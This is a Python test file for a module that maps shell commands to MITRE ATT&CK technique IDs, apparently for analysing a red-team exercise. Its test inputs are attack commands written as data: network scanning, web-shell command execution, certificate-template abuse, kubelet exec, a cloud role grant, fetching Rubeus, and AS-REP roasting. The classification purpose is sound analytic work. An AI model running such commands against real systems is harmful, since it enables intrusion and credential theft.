"""Command-to-technique rules for the ARTEX Mizan Chain run (synthetic commands only)."""

from apt_next_step import mizan


def ids(command):
    return {t for t, _ in mizan.label(command)}


def test_scan_is_network_service_discovery():
    assert "T1046" in ids("nohup nmap -Pn -n -p 445 --open 10.10.1.0/24 -oN scan.txt")


def test_web_shell_upload_and_use():
    assert "T1505" in ids('curl -s "http://203.0.113.5/uploads/kyc/x/s.ASHX?c=whoami"')
    assert "T1033" in ids('curl -s "http://203.0.113.5/uploads/kyc/x/s.ASHX?c=whoami"')


def test_certificate_abuse():
    assert "T1649" in ids("./w.sh 'Certify.exe enum-templates --filter-vulnerable'")


def test_kubelet_exec_is_container_admin_command():
    assert "T1609" in ids('curl -sk -X POST "https://10.0.0.11:10250/run/ns/pod/c?cmd=ls"')


def test_cloud_role_grant():
    cmd = 'POST https://graph.microsoft.com/v1.0/directoryRoles/abc/members/$ref'
    assert "T1098" in ids(cmd)


def test_local_file_reading_is_not_a_technique():
    assert ids("cat notes.txt | head -20") == set()


def test_worker_from_task_folder():
    assert mizan.worker_id("cd /app/data/tasks/13/i237; python3 run.py") == "i237"
    assert mizan.worker_id("ls -la") is None


def test_collapse_repeats():
    assert mizan.collapse(["T1046", "T1046", "T1190", "T1046"]) == [
        "T1046",
        "T1190",
        "T1046",
    ]


def test_tool_probes_and_downloads_are_not_use():
    assert ids("which hashcat john GetUserSPNs.py 2>/dev/null; echo ---") == set()
    assert "T1558" not in ids(
        'curl -sL -o Rubeus.exe "https://github.com/x/SharpCollection/raw/master/Rubeus.exe"'
    )
    assert "T1558" in ids("./w.sh 'Rubeus.exe asreproast /format:hashcat'")


def test_lifecycles_first_seen_per_worker_and_overall():
    events = [
        ("t1", "i1", "T1046"),
        ("t2", "i2", "T1190"),
        ("t3", "i1", "T1046"),
        ("t4", "i1", "T1033"),
    ]
    lcs = mizan.lifecycles(events)
    assert lcs["i1"] == ("T1046", "T1033")
    assert lcs["all"] == ("T1046", "T1190", "T1033")
